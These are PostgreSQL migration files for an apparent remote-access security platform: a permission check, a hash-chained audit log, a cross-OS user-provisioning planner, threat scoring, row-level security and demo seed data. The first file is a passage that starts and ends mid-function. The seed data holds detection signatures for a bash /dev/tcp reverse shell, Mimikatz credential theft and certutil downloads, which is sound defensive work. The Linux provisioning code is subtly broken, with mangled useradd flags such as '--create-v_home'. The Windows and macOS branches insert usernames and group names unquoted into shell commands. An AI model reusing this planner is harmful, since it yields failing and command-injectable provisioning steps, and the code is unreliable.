    left join winner w on w.setting_key = sd.key
   where p_os is null or p_os = any(sd.os_scope);
$$;

-- ==========================================================================
-- Admin permission check — scope aware, deny wins
-- ==========================================================================
create or replace function has_permission(
  p_principal  uuid,
  p_perm       text,
  p_scope_kind text default 'tenant',
  p_scope_id   uuid default null
) returns boolean language sql stable as $$
  select coalesce(bool_or(arp.effect = 'allow'), false)
     and not coalesce(bool_or(arp.effect = 'deny'), false)
    from admin_role_assignment ara
    join admin_role_permission arp on arp.role_id = ara.role_id
   where ara.principal_id = p_principal
     and arp.permission_key = p_perm
     and ara.valid_from <= now()
     and (ara.valid_until is null or ara.valid_until > now())
     and ( ara.scope_kind = 'tenant'
        or (ara.scope_kind = p_scope_kind
            and (ara.scope_id is null or ara.scope_id = p_scope_id)) );
$$;

-- ==========================================================================
-- AUDIT — atomic chained append
-- ==========================================================================
create or replace function audit_append(
  p_tenant uuid, p_category text, p_action text, p_outcome text,
  p_severity text default 'info',
  p_actor jsonb default '{}', p_target jsonb default '{}',
  p_source jsonb default '{}', p_context jsonb default '{}',
  p_policy jsonb default '{}', p_data jsonb default '{}'
) returns table (seq bigint, hash text)
language plpgsql as $$
declare
  v_seq bigint; v_prev text; v_hash text; v_payload text; v_id uuid := gen_random_uuid();
  v_ts timestamptz := now();
begin
  -- serialise per tenant so the chain can never fork
  perform pg_advisory_xact_lock(hashtext(p_tenant::text));

  select a.seq, a.hash into v_seq, v_prev
    from audit_event a where a.tenant_id = p_tenant
    order by a.seq desc limit 1;

  v_seq  := coalesce(v_seq, 0) + 1;
  v_prev := coalesce(v_prev, repeat('0', 64));

  v_payload := v_seq::text || '|' || v_id::text || '|' ||
               extract(epoch from v_ts)::text || '|' || p_category || '|' ||
               p_action || '|' || p_outcome || '|' || p_actor::text || '|' ||
               p_target::text || '|' || p_source::text || '|' || p_data::text;

  v_hash := encode(digest(v_prev || v_payload, 'sha256'), 'hex');

  insert into audit_event (seq, tenant_id, id, ts, category, action, outcome, severity,
                           actor, target, source, context, policy, data, prev_hash, hash)
  values (v_seq, p_tenant, v_id, v_ts, p_category, p_action, p_outcome, p_severity,
          p_actor, p_target, p_source, p_context, p_policy, p_data, v_prev, v_hash);

  return query select v_seq, v_hash;
end $$;

-- Verify the chain; returns first broken sequence or null when intact
create or replace function audit_verify(p_tenant uuid, p_from bigint default 1)
returns table (ok boolean, checked integer, broken_at bigint)
language plpgsql as $$
declare
  r record; v_prev text := null; v_calc text; v_n integer := 0; v_payload text;
begin
  for r in select * from audit_event
            where tenant_id = p_tenant and seq >= p_from order by seq
  loop
    if v_prev is null then v_prev := r.prev_hash; end if;
    v_payload := r.seq::text || '|' || r.id::text || '|' ||
                 extract(epoch from r.ts)::text || '|' || r.category || '|' ||
                 r.action || '|' || r.outcome || '|' || r.actor::text || '|' ||
                 r.target::text || '|' || r.source::text || '|' || r.data::text;
    v_calc := encode(digest(v_prev || v_payload, 'sha256'), 'hex');
    if v_calc <> r.hash or r.prev_hash <> v_prev then
      return query select false, v_n, r.seq; return;
    end if;
    v_prev := r.hash; v_n := v_n + 1;
  end loop;
  return query select true, v_n, null::bigint;
end $$;

-- ==========================================================================
-- CROSS-OS LOCAL USER PROVISIONING PLANNER
-- Emits the exact command sequence for Windows / Linux / macOS.
-- ==========================================================================
create or replace function plan_local_user(
  p_os        os_family,
  p_operation text,
  p_username  text,
  p_payload   jsonb default '{}'
) returns jsonb language plpgsql immutable as $$
declare
  v_g     text := coalesce(p_payload->>'primary_group', '');
  v_shell text := coalesce(p_payload->>'login_shell', '/bin/bash');
  v_home  text := coalesce(p_payload->>'home_dir', '');
  v_full  text := coalesce(p_payload->>'full_name', p_username);
  v_exp   text := p_payload->>'expires_on';
  steps jsonb := '[]'::jsonb;
  v_add   text[];
begin
  if p_os = 'windows' then
    case p_operation
      when 'create_user' then
        steps := jsonb_build_array(
          jsonb_build_object('cmd','powershell','args',
            format('New-LocalUser -Name "%s" -FullName "%s" -Password $SecurePw -PasswordNeverExpires:$false',
                   p_username, v_full)),
          jsonb_build_object('cmd','powershell','args',
            format('Add-LocalGroupMember -Group "%s" -Member "%s"',
                   coalesce(nullif(v_g,''),'Remote Desktop Users'), p_username)));
        if v_exp is not null then
          steps := steps || jsonb_build_array(jsonb_build_object('cmd','cmd','args',
            format('net user "%s" /expires:%s', p_username, v_exp)));
        end if;
      when 'delete_user' then
        steps := jsonb_build_array(
          jsonb_build_object('cmd','powershell','args',
            format('Remove-LocalUser -Name "%s"', p_username)));
      when 'disable_user' then
        steps := jsonb_build_array(jsonb_build_object('cmd','powershell','args',
          format('Disable-LocalUser -Name "%s"', p_username)));
      when 'enable_user' then
        steps := jsonb_build_array(jsonb_build_object('cmd','powershell','args',
          format('Enable-LocalUser -Name "%s"', p_username)));
      when 'reset_password','rotate_password' then
        steps := jsonb_build_array(jsonb_build_object('cmd','powershell','args',
          format('Set-LocalUser -Name "%s" -Password $SecurePw', p_username)));
      when 'add_group' then
        steps := jsonb_build_array(jsonb_build_object('cmd','powershell','args',
          format('Add-LocalGroupMember -Group "%s" -Member "%s"', p_payload->>'group', p_username)));
      when 'remove_group' then
        steps := jsonb_build_array(jsonb_build_object('cmd','powershell','args',
          format('Remove-LocalGroupMember -Group "%s" -Member "%s"', p_payload->>'group', p_username)));
      when 'set_expiry' then
        steps := jsonb_build_array(jsonb_build_object('cmd','cmd','args',
          format('net user "%s" /expires:%s', p_username, coalesce(v_exp,'never'))));
      else steps := '[]'::jsonb;
    end case;

  elsif p_os = 'linux' then
    case p_operation
      when 'create_user' then
        v_add := array[]::text[];
        v_add := v_add || format('useradd --create-v_home --v_shell %s --comment %L',
                             v_shell, v_full);
        if nullif(v_g,'') is not null then v_add[array_length(v_add,1)] :=
          v_add[array_length(v_add,1)] || format(' --gid %s', quote_ident(v_g)); end if;
        if v_home <> '' then v_add[array_length(v_add,1)] :=
          v_add[array_length(v_add,1)] || format(' --v_home-dir %s', v_home); end if;
        if v_exp is not null then v_add[array_length(v_add,1)] :=
          v_add[array_length(v_add,1)] || format(' --expiredate %s', v_exp); end if;
        steps := jsonb_build_array(
          jsonb_build_object('cmd','sh','args', v_add[1] || ' ' || quote_ident(p_username)),
          jsonb_build_object('cmd','sh','args',
            format('chpasswd <<< %L', p_username || ':$PLAINTEXT')),
          jsonb_build_object('cmd','sh','args',
            format('chage --maxdays %s %s',
                   coalesce(p_payload->>'rotate_days','90'), quote_ident(p_username))));
      when 'delete_user' then
        steps := jsonb_build_array(jsonb_build_object('cmd','sh','args',
          format('userdel --remove %s', quote_ident(p_username))));
      when 'disable_user' then
        steps := jsonb_build_array(jsonb_build_object('cmd','sh','args',
          format('usermod --lock --expiredate 1 %s', quote_ident(p_username))));
      when 'enable_user' then
        steps := jsonb_build_array(jsonb_build_object('cmd','sh','args',
          format('usermod --unlock --expiredate "" %s', quote_ident(p_username))));
      when 'reset_password','rotate_password' then
        steps := jsonb_build_array(jsonb_build_object('cmd','sh','args',
          format('chpasswd <<< %L', p_username || ':$PLAINTEXT')));
      when 'add_group' then
        steps := jsonb_build_array(jsonb_build_object('cmd','sh','args',
          format('usermod --append --groups %s %s',
                 quote_ident(p_payload->>'group'), quote_ident(p_username))));
      when 'remove_group' then
        steps := jsonb_build_array(jsonb_build_object('cmd','sh','args',
          format('gpasswd --delete %s %s',
                 quote_ident(p_username), quote_ident(p_payload->>'group'))));
      when 'set_expiry' then
        steps := jsonb_build_array(jsonb_build_object('cmd','sh','args',
          format('chage --expiredate %s %s',
                 coalesce(v_exp,'-1'), quote_ident(p_username))));
      else steps := '[]'::jsonb;
    end case;

  elsif p_os = 'macos' then
    case p_operation
      when 'create_user' then
        steps := jsonb_build_array(
          jsonb_build_object('cmd','sh','args',
            format('dscl . -create /Users/%s', p_username)),
          jsonb_build_object('cmd','sh','args',
            format('dscl . -create /Users/%s UserShell %s', p_username, v_shell)),
          jsonb_build_object('cmd','sh','args',
            format('dscl . -create /Users/%s RealName %L', p_username, v_full)),
          jsonb_build_object('cmd','sh','args',
            format('dscl . -create /Users/%s UniqueID $NEXT_UID', p_username)),
          jsonb_build_object('cmd','sh','args',
            format('dscl . -create /Users/%s PrimaryGroupID %s',
                   p_username, coalesce(p_payload->>'gid_number','20'))),
          jsonb_build_object('cmd','sh','args',
            format('dscl . -create /Users/%s NFSHomeDirectory /Users/%s',
                   p_username, p_username)),
          jsonb_build_object('cmd','sh','args',
            format('dscl . -passwd /Users/%s $PLAINTEXT', p_username)),
          jsonb_build_object('cmd','sh','args',
            format('createhomedir -c -u %s', p_username)));
        if nullif(v_g,'') is not null then
          steps := steps || jsonb_build_array(jsonb_build_object('cmd','sh','args',
            format('dseditgroup -o edit -a %s -t user %s', p_username, v_g)));
        end if;
      when 'delete_user' then
        steps := jsonb_build_array(jsonb_build_object('cmd','sh','args',
          format('sysadminctl -deleteUser %s', p_username)));
      when 'disable_user' then
        steps := jsonb_build_array(jsonb_build_object('cmd','sh','args',
          format('dscl . -create /Users/%s AuthenticationAuthority ";DisabledUser;"', p_username)));
      when 'enable_user' then
        steps := jsonb_build_array(jsonb_build_object('cmd','sh','args',
          format('dscl . -delete /Users/%s AuthenticationAuthority ";DisabledUser;"', p_username)));
      when 'reset_password','rotate_password' then
        steps := jsonb_build_array(jsonb_build_object('cmd','sh','args',
          format('dscl . -passwd /Users/%s $PLAINTEXT', p_username)));
      when 'add_group' then
        steps := jsonb_build_array(jsonb_build_object('cmd','sh','args',
          format('dseditgroup -o edit -a %s -t user %s', p_username, p_payload->>'group')));
      when 'remove_group' then
        steps := jsonb_build_array(jsonb_build_object('cmd','sh','args',
          format('dseditgroup -o edit -d %s -t user %s', p_username, p_payload->>'group')));
      when 'set_expiry' then
        steps := jsonb_build_array(jsonb_build_object('cmd','sh','args',
          format('pwpolicy -u %s -setpolicy "usingExpirationDate=1 expirationDateGMT=%s"',
                 p_username, coalesce(v_exp,'')) ));
      else steps := '[]'::jsonb;
    end case;
  end if;

  return jsonb_build_object('os', p_os, 'operation', p_operation,
                            'username', p_username, 'steps', steps,
                            'step_count', jsonb_array_length(steps));
end $$;

-- Queue a provisioning job with its rendered, OS-correct plan
create or replace function enqueue_provisioning(
  p_tenant uuid, p_host uuid, p_local_user uuid,
  p_operation text, p_payload jsonb default '{}',
  p_requested_by uuid default null
) returns uuid language plpgsql as $$
declare v_os os_family; v_user text; v_plan jsonb; v_id uuid;
begin
  select h.os_family into v_os from host h where h.id = p_host;
  if v_os is null then raise exception 'unknown host %', p_host; end if;

  select lu.username into v_user from local_user lu where lu.id = p_local_user;
  v_user := coalesce(v_user, p_payload->>'username');
  if v_user is null then raise exception 'username required'; end if;

  v_plan := plan_local_user(v_os, p_operation, v_user, p_payload);

  insert into provisioning_job (tenant_id, host_id, local_user_id, operation,
                                os_family, plan, payload, requested_by)
  values (p_tenant, p_host, p_local_user, p_operation, v_os,
          v_plan->'steps', p_payload, p_requested_by)
  returning id into v_id;

  return v_id;
end $$;

-- ==========================================================================
-- THREAT FUSION — combine three engines into one verdict
-- ==========================================================================
create or replace function ip_reputation_score(p_ip inet)
returns table (score smallint, categories text[], sources text[])
language sql stable as $$
  select coalesce(max(r.score), 0)::smallint,
         coalesce(array_agg(distinct c), '{}')  ,
         coalesce(array_agg(distinct r.source), '{}')
    from ip_reputation r
    left join lateral unnest(r.categories) c on true
   where r.cidr >>= p_ip
     and (r.expires_at is null or r.expires_at > now());
$$;

create or replace function fuse_threat_score(
  p_signature smallint default 0,
  p_iprep     smallint default 0,
  p_behavior  smallint default 0
) returns smallint language sql immutable as $$
  -- Weighted fusion with two decisive floors.
  --   * a definite IOC (signature) stands alone
  --   * a confirmed-hostile IP (>=95: botnet C2, TOR exit, active bruteforce)
  --     also stands alone — it needs no behavioural corroboration
  --   * otherwise behaviour dominates, reputation corroborates
  select least(100, greatest(
    p_signature,
    case when p_iprep >= 95 then p_iprep else 0 end,
    round(0.62 * p_behavior + 0.22 * p_iprep + 0.16 * p_signature)
  ))::smallint;
$$;

create or replace function evaluate_threat(
  p_tenant uuid, p_principal uuid, p_session uuid,
  p_ip inet, p_signals jsonb default '[]'
) returns table (fused smallint, severity text, action text, detail jsonb)
language plpgsql stable as $$
declare
  v_sig smallint := 0; v_ip smallint := 0; v_beh smallint := 0;
  v_cats text[]; v_srcs text[]; v_f smallint; v_sev text; v_act text;
  v_engine record; s jsonb;
begin
  for s in select * from jsonb_array_elements(p_signals) loop
    if s->>'engine' = 'signature' then
      v_sig := greatest(v_sig, coalesce((s->>'weight')::smallint,0));
    elsif s->>'engine' = 'behavioral' then
      v_beh := least(100, v_beh + coalesce((s->>'weight')::smallint,0));
    end if;
  end loop;

  select r.score, r.categories, r.sources into v_ip, v_cats, v_srcs
    from ip_reputation_score(p_ip) r;
  v_ip := coalesce(v_ip, 0);

  v_f := fuse_threat_score(v_sig, v_ip, v_beh);

  v_sev := case when v_f >= 85 then 'critical'
                when v_f >= 70 then 'high'
                when v_f >= 45 then 'medium'
                else 'low' end;

  select * into v_engine from threat_engine
   where tenant_id = p_tenant and kind = 'autoresponse' and enabled limit 1;

  v_act := case
    when v_engine is null then 'alert'
    when v_f >= v_engine.threshold then v_engine.action_at_threshold
    when v_f >= 45 then 'alert'
    else 'none' end;

  return query select v_f, v_sev, v_act,
    jsonb_build_object('signature', v_sig, 'iprep', v_ip, 'behavioral', v_beh,
                       'ip_categories', to_jsonb(coalesce(v_cats,'{}')),
                       'ip_sources', to_jsonb(coalesce(v_srcs,'{}')));
end $$;

-- ==========================================================================
-- LICENSING helpers
-- ==========================================================================
create or replace function license_seat_usage(p_license uuid)
returns table (seats integer, used integer, pct numeric)
language sql stable as $$
  select l.seats,
         (select count(distinct s.principal_id)::int
            from session s
           where s.tenant_id = l.tenant_id
             and s.state in ('active','connecting')),
         round(100.0 * (select count(distinct s.principal_id)
                          from session s
                         where s.tenant_id = l.tenant_id
                           and s.state in ('active','connecting')) / nullif(l.seats,0), 1)
    from license l where l.id = p_license;
$$;

create o
```


## `20260729000400_rls.sql`

```sql
-- ============================================================================
-- CITADEL — 0400 ROW LEVEL SECURITY
-- Tenant isolation enforced at the query layer, not the UI.
-- Every policy: service_role bypasses; otherwise tenant_id must match the
-- session GUC citadel.tenant_id set by the API on every request.
-- ============================================================================
set search_path = citadel, public;

do $$
declare t text;
  tenant_scoped text[] := array[
    'directory_source','principal','access_role','admin_role','change_approval',
    'setting_binding','policy_snapshot','site','host_pool','host','application',
    'device','session','license','subscription_plan','invoice','local_user',
    'provisioning_job','provisioning_template','threat_engine','threat_detection',
    'ip_blocklist','behavior_baseline','audit_event','audit_anchor',
    'retention_policy','support_computer','support_session'
  ];
begin
  foreach t in array tenant_scoped loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists tenant_isolation on %I', t);
    execute format($f$
      create policy tenant_isolation on %I
        using (is_service_role() or tenant_id = current_tenant())
        with check (is_service_role() or tenant_id = current_tenant())
    $f$, t);
  end loop;
end $$;

-- Tenant table itself: an admin sees their own tenant and any child tenants (MSP)
alter table tenant enable row level security;
drop policy if exists tenant_self on tenant;
create policy tenant_self on tenant
  using (is_service_role()
         or id = current_tenant()
         or parent_id = current_tenant());

-- Child tables without their own tenant_id inherit via the parent row.
do $$
declare r record;
  child text[][] := array[
    array['principal_membership','principal','member_id'],
    array['mfa_enrollment','principal','principal_id'],
    array['access_role_assignment','access_role','role_id'],
    array['access_role_rule','access_role','role_id'],
    array['admin_role_permission','admin_role','role_id'],
    array['admin_role_assignment','admin_role','role_id'],
    array['application_grant','application','application_id'],
    array['device_binding','device','device_id'],
    array['session_summary','session','session_id'],
    array['session_metric','session','session_id'],
    array['session_application','session','session_id'],
    array['license_activation','license','license_id'],
    array['license_usage','license','license_id'],
    array['threat_response','threat_detection','detection_id'],
    array['setting_binding_history','tenant','tenant_id']
  ];
  i int;
begin
  for i in 1 .. array_length(child,1) loop
    execute format('alter table %I enable row level security', child[i][1]);
    execute format('drop policy if exists tenant_isolation on %I', child[i][1]);
    if child[i][2] = 'tenant' then
      execute format($f$
        create policy tenant_isolation on %I
          using (is_service_role() or tenant_id = current_tenant())
          with check (is_service_role() or tenant_id = current_tenant())
      $f$, child[i][1]);
    else
      execute format($f$
        create policy tenant_isolation on %I
          using (is_service_role() or exists (
            select 1 from %I p where p.id = %I.%I and p.tenant_id = current_tenant()))
          with check (is_service_role() or exists (
            select 1 from %I p where p.id = %I.%I and p.tenant_id = current_tenant()))
      $f$, child[i][1], child[i][2], child[i][1], child[i][3],
           child[i][2], child[i][1], child[i][3]);
    end if;
  end loop;
end $$;

-- Global reference data: readable by all, writable only by service role
do $$
declare t text;
begin
  foreach t in array array['permission','setting_definition','license_edition',
                           'threat_signature','ip_reputation'] loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists ref_read on %I', t);
    execute format('create policy ref_read on %I for select using (true)', t);
    execute format('drop policy if exists ref_write on %I', t);
    execute format($f$create policy ref_write on %I for all
                      using (is_service_role()) with check (is_service_role())$f$, t);
  end loop;
end $$;

-- Audit is insert-only even for the tenant role; triggers block UPDATE/DELETE.
drop policy if exists audit_no_write on audit_event;
create policy audit_insert on audit_event for insert
  with check (is_service_role() or tenant_id = current_tenant());

```


## `20260729000500_seed.sql`

```sql
-- ============================================================================
-- CITADEL — 0500 SEED
-- Reference data + a working demo tenant matching the portal.
-- ============================================================================
set search_path = citadel, public;

-- ------------------------------------------------------------ permissions --
insert into permission (key, category, description, risk) values
 ('session.view','sessions','View live and historical sessions','normal'),
 ('session.shadow','sessions','Shadow a live session','sensitive'),
 ('session.control','sessions','Take input control','sensitive'),
 ('session.disconnect','sessions','Disconnect or log off','normal'),
 ('recording.view','sessions','Play back recordings','sensitive'),
 ('recording.delete','sessions','Delete recordings','critical'),
 ('localuser.create','provisioning','Create local server users','sensitive'),
 ('localuser.delete','provisioning','Delete local server users','sensitive'),
 ('localuser.admin_group','provisioning','Add a local user to an admin group','critical'),
 ('app.publish','publishing','Create or edit published applications','normal'),
 ('host.manage','infrastructure','Add, drain, patch, remove hosts','sensitive'),
 ('ai.tune','security','Tune AI detection thresholds','sensitive'),
 ('ai.disable_engine','security','Disable a detection engine','critical'),
 ('policy.read','policy','Read policy','normal'),
 ('policy.write','policy','Modify policy','sensitive'),
 ('policy.mfa_exempt','policy','Grant MFA exemptions','critical'),
 ('policy.geo_open','policy','Open additional countries','critical'),
 ('rbac.read','rbac','View roles and assignments','normal'),
 ('rbac.write','rbac','Create roles and assign users','sensitive'),
 ('rbac.delegate','rbac','Grant admin roles to others','critical'),
 ('audit.read','audit','Read the audit log','sensitive'),
 ('audit.export','audit','Export audit data','sensitive'),
 ('audit.retention','audit','Change retention or legal hold','critical'),
 ('license.manage','billing','Manage licences','sensitive'),
 ('tenant.manage','billing','Create or suspend tenants','critical')
on conflict (key) do nothing;

-- --------------------------------------------------------------- editions --
insert into license_edition (key, name, rank, modules, list_price_usd) values
 ('desktop','Desktop',1,'{access}',180),
 ('web_mobile','Web Mobile',2,'{access}',250),
 ('enterprise','Enterprise',3,'{access,security,monitor}',290),
 ('ultimate','Ultimate',4,'{access,security,support,monitor,ai,msp}',600)
on conflict (key) do nothing;

-- ------------------------------------------------------ setting catalogue --
insert into setting_definition (key, category, data_type, default_value, merge_strategy, description, os_scope) values
 ('session.idle_timeout_min','session','int','30','most_restrictive','Idle minutes before disconnect','{windows,linux,macos}'),
 ('session.max_duration_min','session','int','720','most_restrictive','Hard session length cap','{windows,linux,macos}'),
 ('session.max_concurrent','session','int','2','most_restrictive','Concurrent sessions per user','{windows,linux,macos}'),
 ('session.high_fps','session','bool','false','override','Enable high frame-rate mode','{windows,linux,macos}'),
 ('redirect.clipboard_in','redirection','bool','true','most_restrictive','Clipboard client to host','{windows,linux,macos}'),
 ('redirect.clipboard_out','redirection','bool','true','most_restrictive','Clipboard host to client','{windows,linux,macos}'),
 ('redirect.drives','redirection','bool','false','most_restrictive','Local drive mapping','{windows,linux,macos}'),
 ('redirect.usb_classes','redirection','list','[]','intersection','Permitted USB device classes','{windows,linux}'),
 ('redirect.printers','redirection','bool','true','most_restrictive','Printer redirection','{windows,linux,macos}'),
 ('security.mfa_required','security','bool','true','most_restrictive','Require MFA at logon','{windows,linux,macos}'),
 ('security.allowed_countries','security','list','[]','intersection','ISO country allow-list; empty means all','{windows,linux,macos}'),
 ('security.allowed_hours','security','json','{}','intersection','Weekly permitted logon windows','{windows,linux,macos}'),
 ('security.trusted_devices_only','security','bool','false','most_restrictive','Only enrolled devices','{windows,linux,macos}'),
 ('dlp.watermark_enabled','dlp','bool','false','override','Overlay user, IP and time watermark','{windows,linux,macos}'),
 ('dlp.file_upload','dlp','bool','true','most_restrictive','Allow client to host transfer','{windows,linux,macos}'),
 ('dlp.file_download','dlp','bool','true','most_restrictive','Allow host to client transfer','{windows,linux,macos}'),
 ('resource.cpu_pct_cap','resource','int','100','most_restrictive','Per-session CPU ceiling','{windows,linux,macos}'),
 ('resource.ram_mb_cap','resource','int','0','most_restrictive','Per-session RAM ceiling, 0 unlimited','{windows,linux,macos}'),
 ('ux.default_landing','ux','string','"portal"','override','portal, desktop or app id','{windows,linux,macos}'),
 ('print.quota_pages_month','print','int','0','most_restrictive','Monthly page quota, 0 unlimited','{windows,linux,macos}'),
 ('linux.allow_sudo','platform','bool','false','most_restrictive','Permit sudo inside published Linux sessions','{linux}'),
 ('linux.x11_forwarding','platform','bool','true','override','Enable X11/Wayland forwarding','{linux}'),
 ('macos.screen_recording_consent','platform','bool','true','most_restrictive','Require TCC consent for screen capture','{macos}'),
 ('macos.fda_required','platform','bool','true','most_restrictive','Agent requires Full Disk Access','{macos}')
on conflict (key) do nothing;

-- -------------------------------------------------------- threat signatures --
insert into threat_signature (sig_id, name, category, os_family, severity, pattern, mitre, source) values
 ('SIG-4471','Mimikatz LSASS access pattern','credential_theft','{windows}','critical',
  '{"parent":"rundll32.exe","target":"lsass.exe","access_mask":"0x1010"}','{T1003.001}','citadel'),
 ('SIG-0912','Ransomware canary file modified','ransomware','{windows,linux,macos}','critical',
  '{"canary_path":"__citadel_canary__","entropy_delta":0.85,"rate_per_sec":40}','{T1486}','citadel'),
 ('SIG-2210','Suspicious LOLBin chain (certutil decode)','lolbin','{windows}','high',
  '{"process":"certutil.exe","cmdline_regex":"-decode|-urlcache"}','{T1140,T1105}','citadel'),
 ('SIG-3301','Linux reverse shell via bash tcp','webshell','{linux}','critical',
  '{"cmdline_regex":"bash -i >& /dev/tcp/"}','{T1059.004}','citadel'),
 ('SIG-3302','Linux persistence via cron injection','persistence','{linux}','high',
  '{"path_regex":"/etc/cron\\\\.(d|daily)/","writer_not_in":["root","puppet"]}','{T1053.003}','citadel'),
 ('SIG-3303','macOS TCC database tampering','defense_evasion','{macos}','critical',
  '{"path":"/Library/Application Support/com.apple.TCC/TCC.db","op":"write"}','{T1548.006}','citadel'),
 ('SIG-3304','macOS unsigned LaunchDaemon installed','persistence','{macos}','high',
  '{"path_regex":"/Library/LaunchDaemons/","codesign":"invalid"}','{T1543.004}','citadel'),
 ('SIG-5150','Impossible-travel credential reuse','credential_theft','{windows,linux,macos}','high',
  '{"geo_velocity_kmh":900}','{T1078}','citadel')
on conflict (sig_id) do nothing;

-- --------------------------------------------------------- ip reputation ----
insert into ip_reputation (cidr, score, categories, source) values
 ('185.220.101.0/24', 100, '{tor,botnet_c2}', 'tor_exit'),
 ('45.155.205.0/24',   82, '{scanner}',       'shodan'),
 ('89.64.12.0/24',     91, '{bruteforce}',    'abuseipdb'),
 ('45.83.220.0/24',    74, '{datacenter,vpn}','citadel_telemetry'),
 ('193.32.162.0/24',   96, '{botnet_c2}',     'spamhaus')
on conflict (cidr, source) do nothing;

-- ============================================================================
-- DEMO TENANT — mirrors the portal
-- ============================================================================
do $$
declare
  t_acme uuid; t_nova uuid; t_pixel uuid; t_harbour uuid; t_meridian uuid;
  p_ravi uuid; p_priya uuid; p_arun uuid; p_dev uuid;
  r_base uuid; r_fin uuid; r_sales uuid; r_contract uuid; r_dba uuid;
  ar_super uuid; ar_sec uuid; ar_l1 uuid; ar_audit uuid;
  pool_fin uuid; pool_sales uuid; pool_design uuid;
  h1 uuid; h2 uuid; h3 uuid; h4 uuid; h5 uuid;
  lic uuid;
begin
  insert into tenant (slug, display_name, status) values
    ('acme-india','Acme India','active') returning id into t_acme;
  insert into tenant (slug, display_name, status, parent_id) values
    ('nova-textiles','Nova Textiles','active', t_acme) returning id into t_nova;
  insert into tenant (slug, display_name, status, parent_id) values
    ('pixel-labs','Pixel Labs','active', t_acme) returning id into t_pixel;
  insert into tenant (slug, display_name, status, parent_id) values
    ('harbour-freight','Harbour Freight Co','trial', t_acme) returning id into t_harbour;
  insert into tenant (slug, display_name, status, parent_id) values
    ('meridian-clinics','Meridian Clinics','suspended', t_acme) returning id into t_meridian;

  -- principals
  insert into principal (tenant_id, kind, upn, display_name, email, attributes) values
   (t_acme,'user','ravi.menon@acme.co.in','Ravi Menon','ravi.menon@acme.co.in',
     '{"department":"IT","office":"Mumbai","employee_type":"staff"}'),
   (t_acme,'user','priya.nair@acme.co.in','Priya Nair','priya.nair@acme.co.in',
     '{"department":"Finance","office":"Mumbai","employee_type":"staff"}'),
   (t_acme,'user','arun.kulkarni@acme.co.in','Arun Kulkarni','arun.kulkarni@acme.co.in',
     '{"department":"Finance","office":"Pune","employee_type":"staff"}'),
   (t_acme,'user','dev.varma@acme.co.in','Dev Varma','dev.varma@acme.co.in',
     '{"department":"Design","office":"Mumbai","employee_type":"staff"}'),
   (t_acme,'service_account',null,'svc-integration',null,'{"department":"IT"}');

  select id into p_ravi  from principal where upn='ravi.menon@acme.co.in';
  select id into p_priya from principal where upn='priya.nair@acme.co.in';
  select id into p_arun  from principal where upn='arun.kulkarni@acme.co.in';
  select id into p_dev   from principal where upn='dev.varma@acme.co.in';

  -- end-user roles
  insert into access_role (tenant_id, name, priority, is_builtin) values
    (t_acme,'Base-User',100,true) returning id into r_base;
  insert into access_role (tenant_id, name, parent_id, priority) values
    (t_acme,'Finance',r_base,200) returning id into r_fin;
  insert into access_role (tenant_id, name, parent_id, priority) values
    (t_acme,'Field-Sales',r_base,150) returning id into r_sales;
  insert into access_role (tenant_id, name, parent_id, priority) values
    (t_acme,'Contractors',r_base,200) returning id into r_contract;
  insert into access_role (tenant_id, name, parent_id, priority) values
    (t_acme,'DBA-Elevated',r_contract,400) returning id into r_dba;

  -- dynamic membership: department = Finance
  insert into access_role_rule (role_id, expression) values
    (r_fin, '{"all":[{"attr":"department","op":"eq","value":"Finance"}]}'),
    (r_contract, '{"all":[{"attr":"employee_type","op":"eq","value":"contractor"}]}');

  insert into access_role_assignment (role_id, principal_id) values
    (r_base, p_ravi), (r_base, p_priya), (r_base, p_arun), (r_base, p_dev);

  -- admin roles
  insert into admin_role (tenant_id, name, is_builtin) values
    (t_acme,'Super Admin',true) returning id into ar_super;
  insert into admin_role (tenant_id, name, is_builtin) values
    (t_acme,'Security Officer',true) returning id into ar_sec;
  insert into admin_role (tenant_id, name, is_builtin) values
    (t_acme,'Helpdesk L1',true) returning id into ar_l1;
  insert into admin_role (tenant_id, name, is_builtin) values
    (t_acme,'Auditor',true) returning id into ar_audit;

  insert into admin_role_permission (role_id, permission_key, effect)
    select ar_super, key, 'allow' from permission;

  insert into admin_role_permission (role_id, permission_key, effect) values
    (ar_sec,'session.view','allow'),(ar_sec,'session.shadow','allow'),
    (ar_sec,'session.disconnect','allow'),(ar_sec,'recording.view','allow'),
    (ar_sec,'policy.read','allow'),(ar_sec,'policy.write','allow'),
    (ar_sec,'ai.tune','allow'),(ar_sec,'audit.read','allow'),
    (ar_sec,'audit.export','allow'),(ar_sec,'localuser.create','allow'),
    (ar_sec,'localuser.delete','allow'),(ar_sec,'rbac.read','allow'),
    (ar_sec,'license.manage','allow'),
    -- separation of duties: cannot delegate to self
    (ar_sec,'rbac.delegate','deny'),(ar_sec,'recording.delete','deny'),
    (ar_sec,'tenant.manage','deny');

  insert into admin_role_permission (role_id, permission_key, effect) values
    (ar_l1,'session.view','allow'),(ar_l1,'session.disconnect','allow');

  insert into admin_role_permission (role_id, permission_key, effect) values
    (ar_audit,'audit.read','allow'),(ar_audit,'audit.export','allow'),
    (ar_audit,'recording.view','allow'),(ar_audit,'session.view','allow'),
    (ar_audit,'audit.retention','deny'),(ar_audit,'recording.delete','deny');

  insert into admin_role_assignment (role_id, principal_id, scope_kind)
    values (ar_sec, p_ravi, 'tenant');

  -- estate
  insert into host_pool (tenant_id, name) values (t_acme,'Finance-Pool') returning id into pool_fin;
  insert into host_pool (tenant_id, name) values (t_acme,'Sales-Pool')   returning id into pool_sales;
  insert into host_pool (tenant_id, name) values (t_acme,'Design-Pool')  returning id into pool_design;

  insert into host (tenant_id,pool_id,hostname,os_family,os_version,arch,state,health_score,agent_version)
   values (t_acme,pool_fin,'SRV-APP-01','windows','Windows Server 2025','x86_64','healthy',96,'4.2.1')
   returning id into h1;
  insert into host (tenant_id,pool_id,hostname,os_family,os_version,arch,state,health_score,agent_version)
   values (t_acme,pool_fin,'SRV-APP-02','windows','Windows Server 2025','x86_64','healthy',91,'4.2.1')
   returning id into h2;
  insert into host (tenant_id,pool_id,hostname,os_family,os_version,arch,state,health_score,agent_version)
   values (t_acme,pool_sales,'SRV-APP-03','windows','Windows Server 2022','x86_64','degraded',63,'4.1.9')
   returning id into h3;
  insert into host (tenant_id,pool_id,hostname,os_family,os_version,distro,kernel,arch,state,health_score,agent_version)
   values (t_acme,pool_design,'LNX-CAD-01','linux','24.04','Ubuntu','6.8.0-41-generic','x86_64','healthy',99,'4.2.1')
   returning id into h4;
